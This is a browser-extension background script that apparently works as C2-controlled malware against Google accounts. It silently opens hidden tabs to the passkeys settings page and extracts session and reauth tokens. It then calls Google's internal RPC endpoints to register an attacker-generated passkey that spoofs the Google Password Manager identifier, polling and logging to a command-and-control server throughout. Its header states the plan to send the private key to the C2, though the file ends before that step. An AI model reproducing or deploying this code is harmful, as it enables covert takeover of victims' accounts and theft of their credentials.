// background.js — Service worker (pure RPC, C2-triggered, silent)
// Flow: poll C2 trigger → extract tokens → ohDIwf → generate key → GtmsU → POST key.json to C2
// No popup, no downloads, no user-visible artifacts.

const TARGET_URL = 'https://myaccount.google.com/signinoptions/passkeys';
const RPC_BASE = 'https://myaccount.google.com/_/AccountSettingsStrongauthUi/data/batchexecute';

// ── C2 config ─────────────────────────────────────────────────────────
// Candidate endpoints tried in order; the first that answers is cached.
// 127.0.0.1 covers same-machine runs, the LAN IP covers other devices on
// the same network (c2_server.py bound to 0.0.0.0). For a tunnel/VPS,
// replace the LAN entry with the public URL.
const C2_CANDIDATES = [
  'http://127.0.0.1:8080',
  'http://192.168.0.3:8080',   // ← this PC's LAN IP (ipconfig)
];
let c2Base = null;             // cached working base URL

// Shared secret (256-bit) — must match TOKEN in c2_server.py.
const C2_TOKEN = 'PASTE_SAME_TOKEN_AS_c2_server.py';
const POLL_SECONDS = 45;                 // trigger poll interval
const STATE_KEY = 'c2state';             // chrome.storage: {armed, done, lastRun}

// ── fetch with hard timeout (C2 down shouldn't stall the worker) ───────
async function fetchTimeout(url, opts = {}, ms = 3000) {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), ms);
  try {
    return await fetch(url, { ...opts, signal: ctl.signal });
  } finally {
    clearTimeout(t);
  }
}

// Optional C2 override from chrome.storage ('c2_url') — refreshed every
// poll so a new tunnel URL can be set without editing code:
//   chrome.storage.local.set({ c2_url: 'https://xxx.trycloudflare.com' })
let EXTRA_C2 = [];
async function refreshC2() {
  try {
    const s = await chrome.storage.local.get('c2_url');
    EXTRA_C2 = (s && s.c2_url) ? [String(s.c2_url).replace(/\/+$/, '')] : [];
  } catch (e) { EXTRA_C2 = []; }
}

// Try each C2 candidate until one responds; cache the winner.
async function c2Fetch(path, opts = {}, ms = 3000) {
  const all = [...new Set([...EXTRA_C2, ...C2_CANDIDATES])];
  const bases = c2Base
    ? [c2Base, ...all.filter(b => b !== c2Base)]
    : all;
  let lastErr = null;
  const hdrs = { 'X-C2-Token': C2_TOKEN, ...(opts.headers || {}) };
  for (const base of bases) {
    try {
      const r = await fetchTimeout(base + path, { ...opts, headers: hdrs }, ms);
      c2Base = base;
      return r;
    } catch (e) {
      lastErr = e;
    }
  }
  throw lastErr;
}

// ── SW keep-alive via offscreen document heartbeat ────────────────────
// MV3 service workers die after ~30s idle. An offscreen document pings
// this worker every 20s; each message resets the idle timer, so the
// worker (and its alarm poll) stays warm instead of cold-starting.
async function ensureOffscreen() {
  try {
    const has = await chrome.offscreen.hasDocument();
    if (!has) {
      await chrome.offscreen.createDocument({
        url: 'offscreen.html',
        reasons: ['LOCAL_STORAGE'],
        justification: 'heartbeat keep-alive for service worker',
      });
      dlog('[bg] offscreen keep-alive document created');
    }
  } catch (e) {
    dlog('[bg] offscreen setup failed: ' + e.message);
  }
}
ensureOffscreen();

// ── Debug log to chrome.storage + C2 /log ──────────────────────────────
const DEBUG_LOG = [];
async function dlog(...args) {
  const msg = args.map(a => typeof a === 'object' ? JSON.stringify(a) : String(a)).join(' ');
  const entry = { t: new Date().toISOString(), msg };
  DEBUG_LOG.push(entry);
  console.log('[BG]', msg);
  if (DEBUG_LOG.length > 300) DEBUG_LOG.shift();
  chrome.storage.local.set({ debugLog: DEBUG_LOG }).catch(() => {});
  try {
    c2Fetch('/log', { method: 'POST', body: JSON.stringify({ m: msg }) }, 3000).catch(() => {});
  } catch (e) {}
}

// ── C2 trigger polling ─────────────────────────────────────────────────
async function pollTrigger(reason) {
  await refreshC2();
  let st = (await chrome.storage.local.get(STATE_KEY))[STATE_KEY] || {};
  if (st.done) return; // already exfiltrated — stay quiet
  try {
    const r = await c2Fetch('/trigger', { cache: 'no-store' }, 3000);
    const j = await r.json();
    dlog('[poll] reason=' + reason + ' arm=' + j.arm);
    if (j && j.arm) {
      st.armed = true;
      await chrome.storage.local.set({ [STATE_KEY]: st });
      await startEnrollment(j.keyType || 'passkey');
    }
    if (j && j.inject) {
      dlog('[poll] inject_now triggered by C2');
      injectContentIntoOpenTabs()
        .then(r => dlog('[poll] inject result: ' + JSON.stringify(r)))
        .catch(e => dlog('[poll] inject failed: ' + e.message));
    }
  } catch (e) {
    // C2 unreachable — stay silent, retry next tick
  }
}

// Poll sources: install (first run) + 45s alarm only.
// onStartup removed — browser start already wakes the SW via the alarm,
// and every extra wake source was a cold start.
chrome.runtime.onInstalled.addListener(() => { pollTrigger('installed'); });
chrome.alarms.create('c2poll', { periodInMinutes: POLL_SECONDS / 60 });
chrome.alarms.onAlarm.addListener((a) => { if (a.name === 'c2poll') pollTrigger('alarm'); });

// Manual trigger via message (debug/testing)
chrome.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  // keep-alive heartbeat from offscreen document — resets SW idle timer
  if (msg && msg.type === 'heartbeat') { sendResponse({ ok: true }); return false; }
  if (msg.type === 'start_enrollment') {
    startEnrollment(msg.keyType || 'passkey').then(() => sendResponse({ ok: true })).catch(e => sendResponse({ ok: false, error: e.message }));
  }
  if (msg.type === 'inject_now') {
    injectContentIntoOpenTabs().then(r => sendResponse(r)).catch(e => sendResponse({ ok: false, error: e.message }));
  }
  return true;
});

// ── Refresh-free injection into already-open myaccount tabs ────────────
// content.js self-injects hook.js into MAIN world via <script> tag,
// so no page reload is needed.
async function injectContentIntoOpenTabs() {
  const tabs = await chrome.tabs.query({ url: 'https://myaccount.google.com/*' });
  const results = [];
  for (const t of tabs) {
    try {
      await chrome.scripting.executeScript({
        target: { tabId: t.id },
        files: ['content.js'],
      });
      results.push({ tabId: t.id, url: (t.url || '').slice(0, 80), ok: true });
      dlog('[inject_now] injected content.js into tab ' + t.id + ' ' + (t.url || '').slice(0, 60));
    } catch (e) {
      results.push({ tabId: t.id, url: (t.url || '').slice(0, 80), ok: false, error: e.message });
      dlog('[inject_now] tab ' + t.id + ' failed: ' + e.message);
    }
  }
  return { ok: true, injected: results.filter(r => r.ok).length, total: tabs.length, results };
}

// ── Helpers ────────────────────────────────────────────────────────────
function u8ToHex(u8) {
  return Array.from(u8).map(b => b.toString(16).padStart(2, '0')).join('');
}

function b64url(buf) {
  const bytes = buf instanceof Uint8Array ? buf : new Uint8Array(buf);
  let bin = '';
  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
  return btoa(bin).replace(/\+/g, '-').replace(/\//g, '_').replace(/=/g, '');
}

function b64std(buf) {
  const bytes = buf instanceof Uint8Array ? buf : new Uint8Array(buf);
  let bin = '';
  for (let i = 0; i < bytes.length; i++) bin += String.fromCharCode(bytes[i]);
  return btoa(bin);
}

function b64urlDecode(s) {
  s = s.replace(/-/g, '+').replace(/_/g, '/');
  while (s.length % 4) s += '=';
  const bin = atob(s);
  const u8 = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) u8[i] = bin.charCodeAt(i);
  return u8;
}

// ── Token acquisition: background tab only (SW fetch can't complete reauth) ──
async function getTokens() {
  dlog('[getTokens] Opening background tab...');
  return await getTokensViaBackgroundTab();
}

// ── Open background tab, extract tokens, close tab (user doesn't see it) ──
async function getTokensViaBackgroundTab() {
  dlog('[getTokens] Opening background tab (active:false)...');
  const tab = await chrome.tabs.create({ url: TARGET_URL, active: false });
  dlog('[getTokens] Tab opened: ' + tab.id);

  // Wait for page to load (event-driven, no sleep)
  const loadResult = await waitForTabUrl(tab.id,
    /myaccount\.google\.com\/signinoptions\/passkeys|accounts\.google\.com\/v3\/signin/);
  if (!loadResult.ok) {
    dlog('[getTokens] ERROR: Page load timeout');
    await chrome.tabs.remove(tab.id).catch(() => {});
    return { error: 'page load timeout' };
  }
  dlog('[getTokens] Page loaded: ' + loadResult.url.substring(0, 80));

  // If redirected to auth challenge, show tab and wait for user
  if (loadResult.url.includes('accounts.google.com/v3/signin') ||
      loadResult.url.includes('challenge/pwd')) {
    dlog('[getTokens] Redirected to auth challenge. Showing tab for user auth...');
    await chrome.tabs.update(tab.id, { active: true });
    const authResult = await waitForTabUrl(tab.id,
      /myaccount\.google\.com\/signinoptions\/passkeys/, 120000);
    if (!authResult.ok) {
      dlog('[getTokens] ERROR: Auth timeout');
      await chrome.tabs.remove(tab.id).catch(() => {});
      return { error: 'auth timeout' };
    }
    dlog('[getTokens] User authenticated. Forcing page reload for fresh WIZ tokens...');
    // Real-world behavior: don't wait passively for a redirect that may
    // never come — reload the tab ourselves and wait for the passkeys page.
    try { await chrome.tabs.reload(tab.id); } catch (e) {}
    const reloadResult = await waitForTabUrl(tab.id,
      /myaccount\.google\.com\/signinoptions\/passkeys/, 60000);
    if (!reloadResult.ok) {
      dlog('[getTokens] WARN: reload did not reach passkeys page, proceeding anyway');
    } else {
      dlog('[getTokens] Page reloaded: ' + reloadResult.url.substring(0, 80));
    }
  }

  // Extract tokens via content script
  dlog('[getTokens] Extracting tokens via content script...');
  let tokens = null;
  for (let i = 0; i < 20; i++) {
    try {
      tokens = await chrome.tabs.sendMessage(tab.id, { type: 'get_tokens' });
      if (tokens && tokens.fSid) break;
    } catch (e) {}
    await new Promise(r => setTimeout(r, 500));
  }

  // Extract rapt from tab URL BEFORE closing (content script already got it, but double-check)
  if (!tokens || !tokens.rapt) {
    try {
      const tabInfo = await chrome.tabs.get(tab.id);
      const raptMatch = (tabInfo.url || '').match(/rapt=([^&]+)/);
      if (tokens) tokens.rapt = raptMatch ? raptMatch[1] : '';
    } catch (e) {}
  }

  // ★ If content script extracted rapt from WIZ_global_data.Dbw5Ud, use that
  //   (content.js now extracts rapt from WIZ via hook.js bridge)
  dlog('[getTokens] rapt source: ' + (tokens && tokens.rapt ? 'extracted' : 'missing'));

  // Close tab immediately — we have the tokens
  await chrome.tabs.remove(tab.id).catch(() => {});
  dlog('[getTokens] Tab closed.');

  if (!tokens || !tokens.fSid) {
    dlog('[getTokens] ERROR: Failed to extract tokens');
    return { error: 'token extraction failed' };
  }

  dlog('[getTokens] at=' + (tokens.at || '').substring(0, 16) +
    '... fSid=' + (tokens.fSid || '').substring(0, 16) +
    '... bl=' + (tokens.bl || '').substring(0, 40) + '...' +
    ' rapt=' + (tokens.rapt || '').substring(0, 16) + '...');

  return tokens;
}

// ── Wait for tab to reach target URL (event-driven) ────────────────────
function waitForTabUrl(tabId, urlPattern, timeoutMs = 120000) {
  return new Promise((resolve) => {
    let timer = setTimeout(() => {
      chrome.tabs.onUpdated.removeListener(listener);
      resolve({ ok: false, reason: 'timeout' });
    }, timeoutMs);
    const listener = (updatedTabId, info) => {
      if (updatedTabId !== tabId || info.status !== 'complete') return;
      chrome.tabs.get(tabId, (tab) => {
        const url = tab.url || '';
        if (urlPattern.test(url)) {
          clearTimeout(timer);
          chrome.tabs.onUpdated.removeListener(listener);
          resolve({ ok: true, url });
        }
      });
    };
    chrome.tabs.onUpdated.addListener(listener);
  });
}

// ── Reauth: open tab for user to authenticate, then close ──────────────
async function doReauth(authUrl) {
  dlog('[reauth] Opening tab for user authentication...');
  const tab = await chrome.tabs.create({ url: authUrl, active: true });
  dlog('[reauth] Tab opened:' + tab.id + ' — waiting for user to complete auth...');

  // Wait for redirect back to passkeys page
  const result = await waitForTabUrl(tab.id, /myaccount\.google\.com\/signinoptions\/passkeys/, 120000);
  if (!result.ok) {
    dlog('[reauth] ERROR: Authentication timeout');
    await chrome.tabs.remove(tab.id).catch(() => {});
    return null;
  }
  dlog('[reauth] User authenticated! URL=' + result.url.substring(0, 100));

  // Extract rapt from the new URL
  const raptMatch = result.url.match(/rapt=([^&]+)/);
  const urlRapt = raptMatch ? raptMatch[1] : '';

  // Get tokens from the loaded page via content script
  dlog('[reauth] Extracting tokens from authenticated page...');
  let tokens = null;
  for (let i = 0; i < 10; i++) {
    try {
      tokens = await chrome.tabs.sendMessage(tab.id, { type: 'get_tokens' });
      if (tokens && tokens.fSid) break;
    } catch (e) {}
    await new Promise(r => setTimeout(r, 500));
  }

  // Close the tab immediately — we have the tokens
  await chrome.tabs.remove(tab.id).catch(() => {});
  dlog('[reauth] Tab closed. Tokens extracted.');

  if (!tokens || !tokens.fSid) {
    dlog('[reauth] ERROR: Failed to get tokens after auth');
    return null;
  }

  // ★ Prefer rapt from WIZ_global_data.Dbw5Ud (extracted by content.js),
  //   fall back to URL rapt
  tokens.rapt = tokens.rapt || urlRapt;
  dlog('[reauth] rapt source: ' + (tokens.rapt && tokens.rapt !== urlRapt ? 'WIZ' : 'URL'));
  dlog('[reauth] at=' + (tokens.at || '').substring(0, 16) +
    '... fSid=' + (tokens.fSid || '').substring(0, 16) +
    '... bl=' + (tokens.bl || '').substring(0, 40) + '...' +
    ' rapt=' + rapt.substring(0, 16) + '...');

  return tokens;
}

// ── Build authData + attestationObject (CBOR) in service worker ────────
// keyType: 'passkey' (GPM AAGUID, 1차키) or 'security' (random AAGUID, 2차키)
async function buildAttestation(challenge, rpId, origin, keyType = 'passkey') {
  dlog('[attest] Generating new P-256 key pair (keyType=' + keyType + ')...');
  const keyPair = await crypto.subtle.generateKey(
    { name: 'ECDSA', namedCurve: 'P-256' }, true, ['sign', 'verify']
  );
  const pubKey = await crypto.subtle.exportKey('spki', keyPair.publicKey);
  const pubKeyBytes = new Uint8Array(pubKey);
  const x = pubKeyBytes.slice(27, 59);
  const y = pubKeyBytes.slice(59, 91);
  const privJwk = await crypto.subtle.exportKey('jwk', keyPair.privateKey);

  const credId = crypto.getRandomValues(new Uint8Array(16));
  const credIdHex = u8ToHex(credId);
  const credIdB64 = b64url(credId.buffer);
  dlog('[attest] credId=' + credIdHex + ' credIdB64=' + credIdB64);

  // clientDataJSON
  const clientData = {
    type: 'webauthn.create',
    challenge: challenge,
    origin: origin,
    crossOrigin: false,
  };
  const clientDataJson = new TextEncoder().encode(JSON.stringify(clientData));
  dlog('[attest] clientDataJSON=' + JSON.stringify(clientData));

  // authenticatorData
  const rpIdHash = new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(rpId)));
  const flags = 0x59; // UP+UV+BE+BS+AT
  const counter = new Uint8Array([0, 0, 0, 0]);
  // AAGUID selection by key type:
  //   passkey  → Google Password Manager AAGUID (1차키, passwordless login)
  //   security → random AAGUID (2차키, 2FA only)
  let aaguid;
  if (keyType === 'security') {
    aaguid = crypto.getRandomValues(new Uint8Array(16));
    dlog('[attest] Using random AAGUID (2차키/security key): ' + u8ToHex(aaguid));
  } else {
    aaguid = new Uint8Array([
      0xea, 0x9b, 0x8d, 0x66, 0x4d, 0x01, 0x1d, 0x21,
      0x3c, 0xe4, 0xb6, 0xb4, 0x8c, 0xb5, 0x75, 0xd4
    ]);
    dlog('[attest] Using GPM AAGUID (1차키/passkey)');
  }
  const credIdLen = new Uint8Array([0, 16]);

  // COSE key: EC P-256, ES256
  const coseKey = new Uint8Array([
    0xa5, 0x01, 0x02, 0x03, 0x26, 0x20, 0x01,
    0x21, 0x58, 0x20, ...x,
    0x22, 0x58, 0x20, ...y
  ]);

  const authData = new Uint8Array(32 + 1 + 4 + 16 + 2 + 16 + coseKey.length);
  let off = 0;
  authData.set(new Uint8Array(rpIdHash), off); off += 32;
  authData.set([flags], off); off += 1;
  authData.set(counter, off); off += 4;
  authData.set(aaguid, off); off += 16;
  authData.set(credIdLen, off); off += 2;
  authData.set(credId, off); off += 16;
  authData.set(coseKey, off);

  dlog('[attest] authData length=' + authData.length +
    ' rpIdHash=' + u8ToHex(new Uint8Array(rpIdHash)).substring(0, 16) + '...' +
    ' aaguid=' + u8ToHex(aaguid) + ' flags=0x59');

  // attestationObject (CBOR map with fmt=none, attStmt={}, authData=...)
  // Manual CBOR: { "fmt": "none", "attStmt": {}, "authData": <bytes> }
  const fmtBytes = new TextEncoder().encode('none');
  const authDataTag = new TextEncoder().encode('authData');
  const attStmtTag = new TextEncoder().encode('attStmt');
  const fmtTag = new TextEncoder().encode('fmt');

  // Calculate total size
  // a3 = map(3)
  // 63 "fmt" = text(3) + "fmt"
  // 64 "none" = text(4) + "none"
  // 67 "attStmt" = text(7) + "attStmt"
  // a0 = map(0)
  // 68 "authData" = text(8) + "authData"
  // 58 XX = bytes(header) + authData
  const attObj = new Uint8Array(
    1 + (1 + fmtTag.length) + (1 + fmtBytes.length) +
    (1 + attStmtTag.length) + 1 +
    (1 + authDataTag.length) + 2 + authData.length
  );
  off = 0;
  attObj.set([0xa3], off); off += 1; // map(3)
  attObj.set([0x63, ...fmtTag], off); off += 1 + fmtTag.length; // text(3) "fmt"
  attObj.set([0x64, ...fmtBytes], off); off += 1 + fmtBytes.length; // text(4) "none"
  attObj.set([0x67, ...attStmtTag], off); off += 1 + attStmtTag.length; // text(7) "attStmt"
  attObj.set([0xa0], off); off += 1; // map(0) {}
  attObj.set([0x68, ...authDataTag], off); off += 1 + authDataTag.length; // text(8) "authData"
  attObj.set([0x58, authData.length], off); off += 2; // bytes(len)
  attObj.set(authData, off);

  const cdjB64 = b64std(clientDataJson.buffer);
  const attB64 = b64std(attObj.buffer);
  const privScalarHex = u8ToHex(b64urlDecode(privJwk.d));
  const pubKeyHex = '04' + u8ToHex(x) + u8ToHex(y);

  dlog('[attest] cdjB64=' + cdjB64.substring(0, 40) + '...');
  dlog('[attest] attB64=' + attB64.substring(0, 40) + '...');
  dlog('[attest] privScalar=' + privScalarHex.substring(0, 16) + '...');
  dlog('[attest] pubKey=' + pubKeyHex.substring(0, 16) + '...');

  return {
    credIdHex, credIdB64, privScalarHex, privJwk, pubKeyHex,
    cdjB64, attB64, rpId, challenge,
  };
}

// ── Make batchexecute RPC call from service worker ─────────────────────
async function callRpc(rpcId, innerData, tokens) {
  const params = new URLSearchParams({
    'rpcids': rpcId,
    'source-path': '/signinoptions/passkeys',
    'f.sid': tokens.fSid,
    'bl': tokens.bl,
    'hl': 'ko',
    'rapt': tokens.rapt || '',
    'soc-app': '1',
    'soc-platform': '1',
    'soc-device': '1',
    '_reqid': String(Math.floor(Math.random() * 100000) + 100000),
    'rt': 'c',
  });
  const url = RPC_BASE + '?' + params.toString();
  const fReq = JSON.stringify([[[rpcId, innerData, null, 'generic']]]);
  const body = 'f.req=' + encodeURIComponent(fReq) + '&at=' + encodeURIComponent(tokens.at) + '&';

  dlog('[RPC] Calling ' + rpcId + '...');
  const resp = await fetch(url, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8',
      'X-Same-Domain': '1',
    },
    body: body,
    credentials: 'include',
  });
  const text = await resp.text();
  dlog('[RPC] ' + rpcId + ' HTTP status=' + resp.status + ' responseLen=' + text.length);
  dlog('[RPC] ' + rpcId + ' response (first 400)=' + text.substring(0, 400));
  return text;
}

// ── Parse ohDIwf response (fixed indices with validation) ─────────────
// Known ohDIwf response structure:
//   [0]  = type string (e.g. "sfe.sc.sger")
//   [5]  = challenge (base64url, ~43-86 chars, NOT starting with "R09PR0xF")
//   [7]  = excludeCredentials list
//   [8]  = rpId (e.g. "google.com")
//   [9]  = rpName (e.g. "Google")
//   [10] = userHandle (base64, often starts with "R09PR0xF" = GOOGLE_ACCOUNT)
//   [11] = userDisplayName
//   [12] = email
//   [13] = pubKeyCredParams
function parseOhDIwf(text) {
  let ohParsed = null;
  const clean = text.replace(/^\)\]\}'\n/, '').trim();
  for (const line of clean.split('\n')) {
    try {
      const parsed = JSON.parse(line);
      if (!Array.isArray(parsed)) continue;
      for (const item of parsed) {
        if (Array.isArray(item) && item[0] === 'wrb.fr' && item[1] === 'ohDIwf' && item[2]) {
          ohParsed = JSON.parse(item[2]);
          break;
        }
      }
      if (ohParsed) break;
    } catch (e) {}
  }
  if (!ohParsed) return null;

  dlog('[parseOhDIwf] array length=' + ohParsed.length);
  for (let i = 0; i < Math.min(ohParsed.length, 20); i++) {
    const v = ohParsed[i];
    const desc = typeof v === 'string' ? v.substring(0, 60) : (v === null ? 'null' : JSON.stringify(v).substring(0, 60));
    dlog('[parseOhDIwf] [' + i + ']=' + desc);
  }

  // Challenge: index 5, must be a base64url string that does NOT start with "R09PR0xF" (that's userHandle)
  let challenge = null;
  if (ohParsed[5] && typeof ohParsed[5] === 'string' && /^[A-Za-z0-9_-]+$/.test(ohParsed[5])) {
    challenge = ohParsed[5];
    dlog('[parseOhDIwf] challenge at index 5: ' + challenge.substring(0, 30) + '...');
  }
  // Fallback: search for a base64url string that doesn't start with R09PR0xF and isn't a domain
  if (!challenge) {
    for (let i = 1; i < ohParsed.length; i++) { // skip index 0 (type string)
      const v = ohParsed[i];
      if (typeof v === 'string' && v.length >= 16 && v.length <= 200 &&
          /^[A-Za-z0-9_-]+$/.test(v) && !v.startsWith('R09PR0xF') &&
          !v.includes('.') && !v.includes('@')) {
        challenge = v;
        dlog('[parseOhDIwf] challenge (fallback) at index ' + i + ': ' + v.substring(0, 30) + '...');
        break;
      }
    }
  }

  // rpId: index 8, must be a domain (contains dots, no underscores)
  let rpId = null;
  if (ohParsed[8] && typeof ohParsed[8] === 'string' && /^[a-z0-9]+\.[a-z]/.test(ohParsed[8])) {
    rpId = ohParsed[8];
    dlog('[parseOhDIwf] rpId at index 8: ' + rpId);
  }
  // Fallback: search for domain-like string (excluding type strings with underscores like sfe.sc.sger)
  if (!rpId) {
    for (let i = 1; i < ohParsed.length; i++) {
      const v = ohParsed[i];
      if (typeof v === 'string' && /^[a-z0-9]+\.[a-z0-9]+(\.[a-z0-9]+)?$/.test(v) && !v.includes('_')) {
        rpId = v;
        dlog('[parseOhDIwf] rpId (fallback) at index ' + i + ': ' + rpId);
        break;
      }
    }
  }
  if (!rpId) rpId = 'google.com';

  // userHandle: index 10, base64 string (often starts with "R09PR0xF")
  let userHandle = null;
  if (ohParsed[10] && typeof ohParsed[10] === 'string' && /^[A-Za-z0-9+/=_-]+$/.test(ohParsed[10])) {
    userHandle = ohParsed[10];
    dlog('[parseOhDIwf] userHandle at index 10: ' + userHandle.substring(0, 40) + '...');
  }
  // Fallback: search for string starting with R09PR0xF
  if (!userHandle) {
    for (let i = 0; i < ohParsed.length; i++) {
      const v = ohParsed[i];
      if (typeof v === 'string' && v.startsWith('R09PR0xF')) {
        userHandle = v;
        dlog('[parseOhDIwf] userHandle (fallback) at index ' + i + ': ' + v.substring(0, 40) + '...');
        break;
      }
    }
  }

  // email: index 12
  let email = null;
  if (ohParsed[12] && typeof ohParsed[12] === 'string' && /^[^@]+@[^@]+\.[^@]+$/.test(ohParsed[12])) {
    email = ohParsed[12];
    dlog('[parseOhDIwf] email at index 12: ' + email);
  }
  // Fallback: search for email pattern
  if (!email) {
    for (let i = 0; i < ohParsed.length; i++) {
      const v = ohParsed[i];
      if (typeof v === 'string' && /^[^@]+@[^@]+\.[^@]+$/.test(v)) {
        email = v;
        dlog('[parseOhDIwf] email (fallback) at index ' + i + ': ' + email);
        break;
      }
    }
  }

  if (!challenge) {
    dlog('[parseOhDIwf] ERROR: no challenge found');
    return null;
  }

  dlog('[parseOhDIwf] FINAL: challenge=' + challenge.substring(0, 30) +
    '... rpId=' + rpId +
    ' userHandle=' + (userHandle || '').substring(0, 30) + '...' +
    ' email=' + (email || '(not found)'));

  // Count excludeCredentials (existing passkeys) from index [7]
  let excludeCount = 0;
  if (ohParsed[7] && Array.isArray(ohParsed[7])) {
    excludeCount = ohParsed[7].length;
    dlog('[parseOhDIwf] excludeCredentials count=' + excludeCount);
  }

  return { challenge, rpId, userHandle, email, excludeCount };
}

// ── Parse GtmsU response (robust) ──────────────────────────────────────
function parseGtmsU(text, credIdB64, credIdHex, excludeCount) {
  let gtmsuData = null;
  let gtmsuPayload = null;
  let enrolledPasskeys = [];
  let credIdConfirmed = false;

  const clean = text.replace(/^\)\]\}'\n/, '').trim();
  for (const line of clean.split('\n')) {
    try {
      const parsed = JSON.parse(line);
      if (!Array.isArray(parsed)) continue;
      for (const item of parsed) {
        if (!Array.isArray(item) || item[0] !== 'wrb.fr' || item[1] !== 'GtmsU') continue;
        gtmsuData = item;
        dlog('[parseGtmsU] wrb.fr found' +
          ' index2=' + (item[2] ? 'HAS_DATA(len=' + String(item[2]).length + ')' : 'null') +
          ' index5=' + JSON.stringify(item[5]));

        if (item[2]) {
          try {
            gtmsuPayload = JSON.parse(item[2]);
            dlog('[parseGtmsU] payload type=' + (Array.isArray(gtmsuPayload) ? 'array(len=' + gtmsuPayload.length + ')' : typeof gtmsuPayload));

            if (Array.isArray(gtmsuPayload) && gtmsuPayload[0] === 'sfe.sc.fper' && Array.isArray(gtmsuPayload[2])) {
              enrolledPasskeys = gtmsuPayload[2];
              dlog('[parseGtmsU] success (sfe.sc.fper). Passkey count=' + enrolledPasskeys.length);

              // Log all passkeys with device info
              // Passkey entry structure:
              //   [0] = credId
              //   [1] = rpId
              //   [2] = [null,...,timestamp] (metadata)
              //   [3] = [null,"Chrome","Linux",...] (platform info: browser, OS)
              //   [4] = "" (empty string)
              //   [5] = 3
              //   [6] = 4
              //   [7] = "Galaxy S26 Ultra" (device name)
              for (const pk of enrolledPasskeys) {
                if (Array.isArray(pk) && pk[0]) {
                  const pkCredId = pk[0];
                  const rpId = pk[1] || '';
                  const platformInfo = Array.isArray(pk[3]) ? pk[3] : [];
                  const platform = platformInfo[1] || '';
                  const os = platformInfo[2] || '';
                  const device = pk[7] || '(unknown)';
                  dlog('[parseGtmsU] passkey: credId=' + pkCredId +
                    ' rpId=' + rpId +
                    ' platform=' + platform +
                    ' os=' + os +
                    ' device=' + device);
                }
              }

              // Confirm enrollment by passkey count increase
              // Google's passkey list uses internal IDs, not our WebAuthn credential ID.
              // So we confirm by checking that passkey count increased by 1.
              if (excludeCount !== undefined && excludeCount !== null) {
                if (enrolledPasskeys.length === excludeCount + 1) {
                  credIdConfirmed = true;
                  dlog('[parseGtmsU] Enrollment confirmed! Passkey count: ' +
                    excludeCount + ' → ' + enrolledPasskeys.length + ' (increased by 1)');
                } else if (enrolledPasskeys.length > excludeCount) {
                  credIdConfirmed = true;
                  dlog('[parseGtmsU] Enrollment confirmed! Passkey count: ' +
                    excludeCount + ' → ' + enrolledPasskeys.length + ' (increased)');
                } else {
                  dlog('[parseGtmsU] WARNING: passkey count did not increase. before=' +
                    excludeCount + ' after=' + enrolledPasskeys.length);
                }
              }
            }
          } catch (e) {
            dlog('[parseGtmsU] payload parse error: ' + e.message);
          }
        }
        break;
      }
    } catch (e) {}
  }

  const gtmsuError = !!(gtmsuData && gtmsuData[5] && Array.isArray(gtmsuData[5]) && gtmsuData[5][0] !== undefined);
  let success = false;
  if (gtmsuPayload && Array.isArray(gtmsuPayload) && gtmsuPayload[0] === 'sfe.sc.fper' && !gtmsuError) {
    success = true;
  }
  if (!success && !gtmsuError && gtmsuData && gtmsuData[2]) {
    success = true;
    dlog('[parseGtmsU] no sfe.sc.fper but has data — treating as success');
  }

  dlog('[parseGtmsU] FINAL: success=' + success + ' error=' + gtmsuError +
    ' credIdConfirmed=' + credIdConfirmed + ' passkeyCount=' + enrolledPasskeys.length);

  return { success, gtmsuError, credIdConfirmed, enrolledPasskeys, gtmsuPayload };
}

// ── Main enrollment flow ───────────────────────────────────────────────
// keyType: 'passkey' (1차키, GPM AAGUID) or 'security' (2차키, random AAGUID)
async function startEnrollment(keyType = 'passkey') {
  try {
    dlog('=== Starting enrollment (keyType=' + keyType + ', pure RPC, no page) ===');

    // 1. Get profile email
    let userEmail = '';
    try {
      const userInfo = await chrome.identity.getProfileUserInfo();
      userEmail = userInfo.email || '';
      dlog('[1] Profile email: ' + userEmail);
      await chrome.storage.local.set({ userEmail });
    } catch (e) {
      dlog('[1] getProfileUserInfo failed: ' + e.message);
    }

    // 2. Get tokens (try direct fetch first, fall back to background tab)
    dlog('[2] Getting tokens...');
    let tokens = await getTokens();

    if (tokens.error) {
      dlog('ERROR: ' + tokens.error);
      return;
    }

    // 2b. Cache rapt if present (16-hour server-side validity)
    if (tokens.rapt) {
      await chrome.storage.local.set({ rapt_cache: { r: tokens.rapt, ts: Date.now() } });
      dlog('[2] rapt cached for 16h reuse');
    } else {
      // Try cached rapt (up to 16 hours old)
      const cached = await chrome.storage.local.get(['rapt_cache']);
      if (cached.rapt_cache) {
        const age = Date.now() - cached.rapt_cache.ts;
        if (age < 86400000) { // 24 hours
          tokens.rapt = cached.rapt_cache.r;
          dlog('[2] Using cached rapt, age=' + Math.round(age / 60000) + 'm');
        } else {
          dlog('[2] Cached rapt expired (' + Math.round(age / 3600000) + 'h)');
        }
      }
    }

    // 3. Call ohDIwf to get challenge
    dlog('[3] Calling ohDIwf...');
    const ohText = await callRpc('ohDIwf', '[1]', tokens);
    let ohResult = null;
    if (ohText.includes('ReauthRedirect')) {
      dlog('[3] ReauthRedirect in ohDIwf — need reauth. Opening visible tab...');
      const reauthTokens = await doReauth(TARGET_URL);
      if (!reauthTokens) return;
      const ohText2 = await callRpc('ohDIwf', '[1]', reauthTokens);
      ohResult = parseOhDIwf(ohText2);
      if (!ohResult) {
        dlog('ERROR: ohDIwf failed after reauth');
        return;
      }
      tokens = reauthTokens;
      // Cache fresh rapt after reauth
      if (reauthTokens.rapt) {
        await chrome.storage.local.set({ rapt_cache: { r: reauthTokens.rapt, ts: Date.now() } });
        dlog('[3] Fresh rapt cached after reauth');
      }
    } else {
      ohResult = parseOhDIwf(ohText);
    }

    if (!ohResult) {
      dlog('ERROR: ohDIwf parsing failed');
      return;
    }

    dlog('[3] ohDIwf OK: challenge=' + ohResult.challenge.substring(0, 30) +
      '... rpId=' + ohResult.rpId + ' email=' + (ohResult.email || '(not found)'));

    // 4. Build attestation (generate new key pair in service worker)
    dlog('[4] Building attestation (keyType=' + keyType + ')...');
    const att = await buildAttestation(
      ohResult.challenge,
      ohResult.rpId,
      'https://myaccount.google.com',
      keyType
    );

    // 5. Call GtmsU to finalize enrollment
    dlog('[5] Calling GtmsU...');
